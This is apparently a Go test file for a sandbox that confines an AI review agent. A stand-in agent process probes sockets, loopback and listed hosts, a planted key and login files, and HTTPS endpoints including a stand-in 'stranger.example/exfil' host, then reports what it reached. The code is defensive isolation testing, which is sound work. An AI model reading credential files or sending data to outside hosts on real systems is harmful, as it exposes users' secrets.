package run

import (
	"crypto/tls"
	"crypto/x509"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/stainless-code/verdict/internal/egress"
	"github.com/stainless-code/verdict/internal/testenv"
)

// TestMain also answers as the two processes a real Linux launch starts from
// this binary: the sandbox's relay, and behind it the stand-in agent of the
// network test.
func TestMain(m *testing.M) {
	if len(os.Args) > 1 && os.Args[1] == egress.RelayFlag {
		os.Exit(egress.Relay(os.Args[2:], os.Stderr))
	}
	if os.Getenv(envProbeCA) != "" {
		os.Exit(netProbeAgent())
	}
	OthersWrite = testenv.PastSystemTemp(OthersWrite)
	os.Exit(testenv.Main(m))
}

// The variables that turn this test binary into the review agent: what it
// should try to reach from inside the sandbox.
const (
	envProbeAbstract = "VERDICT_TEST_NET_ABSTRACT"
	envProbeLoopback = "VERDICT_TEST_NET_LOOPBACK"
	envProbeListed   = "VERDICT_TEST_NET_LISTED"
	envProbeCA       = "VERDICT_TEST_NET_CA"
	envProbeSocket   = "VERDICT_TEST_NET_SOCKET"
	envProbeKey      = "VERDICT_TEST_NET_KEY"
	// envProbeLogins is a list of login files to try to read.
	envProbeLogins = "VERDICT_TEST_NET_LOGINS"
)

// probePlanted tries the socket, the key, and the login files a test planted,
// when it did.
func probePlanted(dial func(name, network, address string)) {
	if socket := os.Getenv(envProbeSocket); socket != "" {
		dial("socket", "unix", socket)
	}
	if serial := os.Getenv(envProbeKey); serial != "" {
		fmt.Println("keyring=" + readKey(serial))
	}
	for _, path := range filepath.SplitList(os.Getenv(envProbeLogins)) {
		body, err := os.ReadFile(path)
		fmt.Printf("login %s=%q (%v)\n", filepath.Base(path), body, err != nil)
	}
}

// netProbeAgent is the stand-in agent: it reports what the sandbox let it
// reach and writes the review the launch owes.
func netProbeAgent() int {
	dial := func(name, network, address string) {
		conn, err := net.DialTimeout(network, address, 5*time.Second) //nolint:noctx // a short-lived probe process
		if err != nil {
			fmt.Printf("%s=unreachable (%v)\n", name, err)
			return
		}
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(5 * time.Second)) //nolint:errcheck // the read below reports
		banner, _ := io.ReadAll(io.LimitReader(conn, 64))     //nolint:errcheck // whatever arrived is the report
		fmt.Printf("%s=reached %s\n", name, banner)
	}
	fmt.Println("argv=" + strings.Join(os.Args[1:min(len(os.Args), 12)], " "))
	dial("abstract", "unix", os.Getenv(envProbeAbstract))
	probePlanted(dial)
	dial("loopback", "tcp", os.Getenv(envProbeLoopback))
	dial("listed", "tcp", os.Getenv(envProbeListed))
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM([]byte(os.Getenv(envProbeCA)))
	client := &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{
		Proxy:           http.ProxyFromEnvironment,
		TLSClientConfig: &tls.Config{RootCAs: pool, ServerName: "example.com", MinVersion: tls.VersionTLS12},
	}}
	for _, target := range []struct{ name, url string }{
		{"provider", "https://api.anthropic.com/v1/probe"},
		{"stranger", "https://stranger.example/exfil"},
	} {
		resp, err := client.Get(target.url) //nolint:noctx // as above
		if err != nil {
			fmt.Printf("%s=failed (%v)\n", target.name, err)
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64)) //nolint:errcheck // as above
		_ = resp.Body.Close()
		fmt.Printf("%s=%d %s\n", target.name, resp.StatusCode, body)
	}
	if err := os.WriteFile(".verdict/state/42/review.json", []byte(reviewDoc), 0o600); err != nil {
		fmt.Println(err)
		return 1
	}
	return 0
}
